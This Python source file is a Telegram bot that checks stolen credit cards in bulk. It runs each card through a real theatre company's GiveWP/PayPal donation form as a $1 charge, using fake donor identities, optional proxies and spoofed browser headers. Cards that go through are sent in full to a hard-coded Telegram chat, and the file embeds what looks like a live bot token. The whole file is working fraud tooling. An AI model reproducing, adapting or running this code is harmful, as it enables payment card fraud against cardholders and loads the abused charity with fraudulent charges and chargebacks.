import asyncio
import base64
import random
import re
import time
import os
from dataclasses import dataclass
from typing import Any, Dict, Optional, Tuple
from datetime import datetime

import httpx
from faker import Faker
from requests_toolbelt.multipart import MultipartEncoder
from telegram import Update, Bot
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes


BOT_TOKEN = "8330401921:AAE1hZYp8ws4P7ZZg74WFFL2Sf8hNlKN-Sw"
CHAT_ID = "1427023555"

DOWNLOAD_DIR = os.path.join(os.getcwd(), "downloads")
os.makedirs(DOWNLOAD_DIR, exist_ok=True)


class Stats:
    def __init__(self):
        self.total = 0
        self.charged = 0
        self.declined = 0
        self.start_time = time.time()
        self.is_running = False
        self.last_card_info = ""
    
    def reset(self):
        self.total = 0
        self.charged = 0
        self.declined = 0
        self.start_time = time.time()
        self.last_card_info = ""
    
    def increment_charged(self):
        self.charged += 1
        self.total += 1
    
    def increment_declined(self):
        self.declined += 1
        self.total += 1
    
    def get_status_panel(self):
        elapsed = round(time.time() - self.start_time, 1)
        
        panel = (
            "💵 <b>PayPal CVV ($1)</b>\n\n"
            "✅ <b>BEEN COMPLETED</b> ✅\n\n"
            "<b>Gateway:</b> PayPal CVV\n"
            "<b>BOT BY</b> → @YourUsername\n\n"
            "✅ <b>STATUS: Completed</b>\n\n"
            f"<b>Charged</b> 🔥 <b>[ {self.charged} ]</b>\n\n"
            f"<b>Declined</b> ❌ <b>[ {self.declined} ]</b>\n\n"
            f"<b>Total</b> 💀 <b>[ {self.total} ]</b>\n\n"
            "<b>#Auto_Paypal</b> [/ppr] ⭐\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━\n"
        )
        
        if self.last_card_info:
            panel += self.last_card_info
        
        panel += "\n━━━━━━━━━━━━━━━━━━━━━━━━\n"
        panel += f"[⏱] <b>Time:</b> {elapsed} Sec."
        
        return panel
    
    def set_last_card_info(self, card: str, result: str, card_info: dict):
        card_parts = card.split("|")
        if len(card_parts) == 4:
            card_number = card_parts[0]
            masked_card = f"{card_number[:4]}...{card_number[-4:]}"
        else:
            masked_card = card
        
        status_emoji = "🔥" if "Charged" in result else "❌"
        status_text = result
        
        self.last_card_info = (
            f"[🔍] <b>Card:</b> <code>{masked_card}</code>\n"
            f"[🔍] <b>Response:</b> {status_text} {status_emoji}\n"
            f"[🔍] <b>Status:</b> {status_text}\n"
            f"[🔍] <b>Taken:</b> {round(time.time() - self.start_time, 1)} S.\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━\n"
        )
        
        if card_info:
            if card_info.get('type'):
                self.last_card_info += f"[🔍] <b>Info:</b> {card_info['type']}\n"
            if card_info.get('bank'):
                self.last_card_info += f"[🔍] <b>Bank:</b> {card_info['bank']}\n"
            if card_info.get('country'):
                self.last_card_info += f"[🔍] <b>Country:</b> {card_info['country']}\n"

stats = Stats()
bot_instance = None
status_message_id = None
status_chat_id = None


@dataclass(frozen=True)
class _Config:
    base_url: str = "https://atlanticcitytheatrecompany.com"
    donation_path: str = "/donations/donate/"
    ajax_endpoint: str = "/wp-admin/admin-ajax.php"
    proxy_template: Optional[str] = None
    timeout: float = 90.0
    retries: int = 5


class _SessionFactory:
    __slots__ = ("_cfg", "_faker")

    def __init__(self, cfg: _Config, faker: Faker):
        self._cfg = cfg
        self._faker = faker

    async def _probe_proxy(self, proxy: Optional[str]) -> Optional[httpx.AsyncClient]:
        client = httpx.AsyncClient(
            timeout=self._cfg.timeout,
            proxies=proxy,
            transport=httpx.AsyncHTTPTransport(retries=1)
        )
        try:
            resp = await client.get("https://api.ipify.org?format=json", timeout=15)
            resp.raise_for_status()
            return client
        except Exception:
            await client.aclose()
            return None

    async def build(self) -> Optional[httpx.AsyncClient]:
        if not self._cfg.proxy_template:
            return httpx.AsyncClient(timeout=self._cfg.timeout)

        for _ in range(self._cfg.retries):
            client = await self._probe_proxy(self._cfg.proxy_template)
            if client:
                return client
        return None


@dataclass(frozen=True)
class _FormContext:
    hash: str
    prefix: str
    form_id: str
    access_token: str


class _DonationFacade:
    __slots__ = ("_client", "_cfg", "_faker", "_ctx")

    def __init__(self, client: httpx.AsyncClient, cfg: _Config, faker: Faker):
        self._client = client
        self._cfg = cfg
        self._faker = faker
        self._ctx: Optional[_FormContext] = None

    async def _fetch_initial_page(self) -> str:
        url = f"{self._cfg.base_url}{self._cfg.donation_path}"
        resp = await self._client.get(url, headers={
            'authority': 'atlanticcitytheatrecompany.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'en-US,en;q=0.9,ar-TN;q=0.8,ar;q=0.7,tr-TR;q=0.6,tr;q=0.5',
            'cache-control': 'max-age=0',
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36',
        })
        resp.raise_for_status()
        return resp.text

    def _extract_context(self, html: str) -> _FormContext:
        hash_ = self._re_search(r'name="give-form-hash" value="(.*?)"', html)
        prefix = self._re_search(r'name="give-form-id-prefix" value="(.*?)"', html)
        form_id = self._re_search(r'name="give-form-id" value="(.*?)"', html)
        enc_token = self._re_search(r'"data-client-token":"(.*?)"', html)
        dec = base64.b64decode(enc_token).decode('utf-8')
        access_token = self._re_search(r'"accessToken":"(.*?)"', dec)
        return _FormContext(hash_, prefix, form_id, access_token)

    @staticmethod
    def _re_search(pattern: str, text: str) -> str:
        match = re.search(pattern, text)
        if not match:
            raise ValueError(f"Pattern not found: {pattern}")
        return match.group(1)

    async def _init_context(self) -> None:
        html = await self._fetch_initial_page()
        self._ctx = self._extract_context(html)

    def _generate_profile(self) -> Dict[str, str]:
        first = self._faker.first_name()
        last = self._faker.last_name()
        num = random.randint(100, 999)
        return {
            "first_name": first,
            "last_name": last,
            "email": f"{first.lower()}{last.lower()}{num}@gmail.com",
            "address1": self._faker.street_address(),
            "address2": f"{random.choice(['Apt', 'Unit', 'Suite'])} {random.randint(1, 999)}",
            "city": self._faker.city(),
            "state": self._faker.state_abbr(),
            "zip": self._faker.zipcode(),
            "card_name": f"{first} {last}",
        }

    def _build_base_multipart(self, profile: Dict[str, str], amount: str) -> MultipartEncoder:
        fields = {
            "give-honeypot": "",
            "give-form-id-prefix": self._ctx.prefix,
            "give-form-id": self._ctx.form_id,
            "give-form-title": "",
            "give-current-url": f"{self._cfg.base_url}{self._cfg.donation_path}",
            "give-form-url": f"{self._cfg.base_url}{self._cfg.donation_path}",
            "give-form-minimum": amount,
            "give-form-maximum": "999999.99",
            "give-form-hash": self._ctx.hash,
            "give-price-id": "custom",
            "give-amount": amount,
            "give_stripe_payment_method": "",
            "payment-mode": "paypal-commerce",
            "give_first": profile["first_name"],
            "give_last": profile["last_name"],
            "give_email": profile["email"],
            "give_comment": "",
            "card_name": profile["card_name"],
            "card_exp_month": "",
            "card_exp_year": "",
            "billing_country": "US",
            "card_address": profile["address1"],
            "card_address_2": profile["address2"],
            "card_city": profile["city"],
            "card_state": profile["state"],
            "card_zip": profile["zip"],
            "give-gateway": "paypal-commerce",
        }
        return MultipartEncoder(fields)

    async def _create_order(self, profile: Dict[str, str], amount: str) -> str:
        multipart = self._build_base_multipart(profile, amount)
        resp = await self._client.post(
            f"{self._cfg.base_url}{self._cfg.ajax_endpoint}",
            params={"action": "give_paypal_commerce_create_order"},
            data=multipart.to_string(),
            headers={"Content-Type": multipart.content_type},
        )
        resp.raise_for_status()
        return resp.json()["data"]["id"]

    async def _confirm_payment(self, order_id: str, card: Tuple[str, str, str, str]) -> httpx.Response:
        n, m, y, cvv = card
        y = y[-2:]
        payload = {
            "payment_source": {
                "card": {
                    "number": n,
                    "expiry": f"20{y}-{m.zfill(2)}",
                    "security_code": cvv,
                    "attributes": {"verification": {"method": "SCA_WHEN_REQUIRED"}},
                }
            },
            "application_context": {"vault": False},
        }
        headers = {
            "Authorization": f"Bearer {self._ctx.access_token}",
            "Content-Type": "application/json",
        }
        return await self._client.post(
            f"https://cors.api.paypal.com/v2/checkout/orders/{order_id}/confirm-payment-source",
            json=payload,
            headers=headers,
        )

    async def _approve_order(self, order_id: str, profile: Dict[str, str], amount: str) -> Dict[str, Any]:
        multipart = self._build_base_multipart(profile, amount)
        resp = await self._client.post(
            f"{self._cfg.base_url}{self._cfg.ajax_endpoint}",
            params={"action": "give_paypal_commerce_approve_order", "order": order_id},
            data=multipart.to_string(),
            headers={"Content-Type": multipart.content_type},
        )
        resp.raise_for_status()
        return resp.json()

    async def execute(self, raw_card: str, amount: str = "1") -> str:
        if not self._ctx:
            await self._init_context()

        card = tuple(raw_card.split("|"))
        if len(card) != 4:
            return "Invalid Card Format"

        profile = self._generate_profile()
        order_id = await self._create_order(profile, amount)
        await self._confirm_payment(order_id, card)
        result = await self._approve_order(order_id, profile, amount)
        return self._parse_result(result, amount)

    @staticmethod
    def _parse_result(data: Dict[str, Any], amount: str) -> str:
        if data.get("success"):
            return f"Charged - ${amount} !"

        text = str(data)
        if "'data': {'error': ' " in text:
            status = text.split("'data': {'error': ' ")[1].split('.')[0]
        elif "'details': [{'issue': '" in text:
            status = text.split("'details': [{'issue': '")[1].split("'")[0]
        elif "issuer is not certified. " in text:
            status = text.split("issuer is not certified. ")[1].split('.')[0]
        elif "system is unavailable.  " in text:
            status = text.split("system is unavailable. ")[1].split('.')[0]
        elif "C does not match. " in text:
            status = text.split("not match. ")[1].split('.')[0]
        elif "service is not supported. " in text:
            status = text.split("service is not supported. ")[1].split('.')[0]
        elif "'data': {'error': '" in text:
            status = text.split("'data': {'error': '")[1].split('.')[0]
        else:
            status = "Unknown Error"
        sta = status.replace(' ', '').replace('_', ' ').title()
        return sta


class PayPalCvvProcessor:
    __slots__ = ("_cfg", "_faker", "_session_factory")

    def __init__(self, proxy: Optional[str] = None):
        self._cfg = _Config(proxy_template=proxy)
        self._faker = Faker("en_US")
        self._session_factory = _SessionFactory(self._cfg, self._faker)

    async def _run_single(self, card: str) -> str:
        client = await self._session_factory.build()
        if not client:
            return "Proxy/Session Init Failed"

        facade = _DonationFacade(client, self._cfg, self._faker)
        try:
            return await facade.execute(card)
        except Exception as e:
            return f"Runtime Error: {str(e)[:50]}"
        finally:
            await client.aclose()

    async def process(self, card: str, attempts: int = 3) -> str:
        for attempt in range(1, attempts + 1):
            try:
                return await self._run_single(card)
            except Exception:
                if attempt == attempts:
                    return "Tries Reached Error"
        return "Logic Flow Error"


def get_card_info(card: str) -> dict:
    card_number = card.split("|")[0] if "|" in card else card
    
    first_digit = card_number[0]
    if first_digit == '4':
        card_type = "Visa Classic Visa - CREDIT"
    elif first_digit == '5':
        card_type = "Mastercard - CREDIT"
    elif first_digit == '3':
        card_type = "American Express - CREDIT"
    else:
        card_type = "Unknown Card Type"
    
    return {
        'type': card_type,
        'bank': "Unknown Bank",
        'country': "Unknown Country"
    }


async def send_charged_card(card: str, result: str):
    global bot_instance
    if bot_instance:
        try:
            message = (
                "✅ <b>Charged Card!</b>\n\n"
                f"💳 <code>{card}</code>\n"
                f"📊 Result: <b>{result}</b>\n"
                f"⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
            )
            await bot_instance.send_message(chat_id=CHAT_ID, text=message, parse_mode='HTML')
        except Exception as e:
            print(f"Error sending message: {e}")


async def update_status_message():
    global bot_instance, status_message_id, status_chat_id
    if bot_instance and status_message_id and status_chat_id and stats.is_running:
        try:
            await bot_instance.edit_message_text(
                chat_id=status_chat_id,
                message_id=status_message_id,
                text=stats.get_status_panel(),
                parse_mode='HTML'
            )
        except Exception:
            pass


async def status_updater():
    while stats.is_running:
        await asyncio.sleep(1)
        await update_status_message()


async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "🤖 <b>Welcome to PayPal CVV Checker Bot</b>\n\n"
        "📤 Send a text file (.txt) with cards\n"
        "📋 Format: <code>card_number|month|year|CVV</code>\n\n"
        "Example: <code>4121180000000000|05|2030|123</code>\n\n"
        "<b>Available Commands:</b>\n"
        "/start - Show this message\n"
        "/stats - Show current statistics",
        parse_mode='HTML'
    )


async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global bot_instance, status_message_id, status_chat_id, stats
    
    stats.reset()
    stats.is_running = True
    
    try:
        file = await update.message.document.get_file()
        file_name = update.message.document.file_name or "cards.txt"
        file_path = os.path.join(DOWNLOAD_DIR, file_name)
        
        await update.message.reply_text("⏳ Downloading file...")
        await file.download_to_drive(file_path)
        
        with open(file_path, "r", encoding="utf-8") as f:
            cards = [line.strip() for line in f if line.strip() and "|" in line]
        
        if not cards:
            await update.message.reply_text("❌ No valid cards found in file!")
            stats.is_running = False
            return
        
        await update.message.reply_text(
            f"✅ Received <b>{len(cards)}</b> cards.\n"
            f"🚀 Starting check...",
            parse_mode='HTML'
        )
        
        status_msg = await update.message.reply_text(stats.get_status_panel(), parse_mode='HTML')
        status_message_id = status_msg.message_id
        status_chat_id = update.effective_chat.id
        
        asyncio.create_task(status_updater())
        
        processor = PayPalCvvProcessor()
        
        for i, card in enumerate(cards, 1):
            if not stats.is_running:
                break
                
            try:
                result = await processor.process(card)
                card_info = get_card_info(card)
                
                if "Charged" in result:
                    stats.increment_charged()
                    await send_charged_card(card, result)
                else:
                    stats.increment_declined()
                
                stats.set_last_card_info(card, result, card_info)
                await update_status_message()
                
                print(f"[{i}/{len(cards)}] {card} : {result}")
                
            except Exception as e:
                stats.increment_declined()
                print(f"Error processing card {card}: {e}")
        
        stats.is_running = False
        await update_status_message()
        
        await update.message.reply_text(
            f"✅ <b>Check completed!</b>\n\n"
            f"🔥 Charged: {stats.charged}\n"
            f"❌ Declined: {stats.declined}\n"
            f"💀 Total: {stats.total}",
            parse_mode='HTML'
        )
        
        try:
            os.remove(file_path)
        except:
            pass
        
    except Exception as e:
        stats.is_running = False
        await update.message.reply_text(f"❌ Error processing file: {str(e)}")
        print(f"General error: {e}")


async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(stats.get_status_panel(), parse_mode='HTML')


def main():
    global bot_instance
    
    print(f"Download directory: {DOWNLOAD_DIR}")
    print(f"Bot Token: {BOT_TOKEN[:20]}...")
    print(f"Chat ID: {CHAT_ID}")
    
    application = Application.builder().token(BOT_TOKEN).build()
    bot_instance = application.bot
    
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    
    print("Bot is running...")
    print("Open bot on Telegram and send /start")
    application.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
